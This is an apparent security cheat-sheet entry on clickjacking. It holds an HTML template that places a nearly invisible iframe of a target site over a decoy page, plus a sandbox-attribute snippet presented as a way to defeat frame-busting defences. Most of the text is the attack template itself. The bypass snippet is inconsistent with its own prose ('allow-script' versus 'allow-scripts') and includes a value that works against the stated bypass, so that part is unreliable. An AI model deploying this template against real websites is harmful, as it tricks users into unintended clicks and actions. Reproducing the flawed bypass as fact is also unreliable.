# Clickjacking

Basic template:

```html
<head>
	<style>
		#target_website {
			position:relative;
			width:128px;
			height:128px;
			opacity:0.00001;
			z-index:2;
			}
		#decoy_website {
			position:absolute;
			width:300px;
			height:400px;
			z-index:1;
			}
	</style>
</head>
...
<body>
	<div id="decoy_website">
	...decoy web content here...
	</div>
	<iframe id="target_website" src="https://vulnerable-website.com">
	</iframe>
</body>
```

To bypass frame busting scripts, it's useful to use the iframe `sandbox` attribute with the `allow-forms`, `allow-scripts`, `allow-top-navigation`; when these values are set, the irame buster script can be neutralized as the iframe cannot check whether or not it is the top window:

```html
<iframe id="victim_website" src="https://victim-website.com" sandbox="allow-forms allow-script allow-top-navigation"></iframe>
```
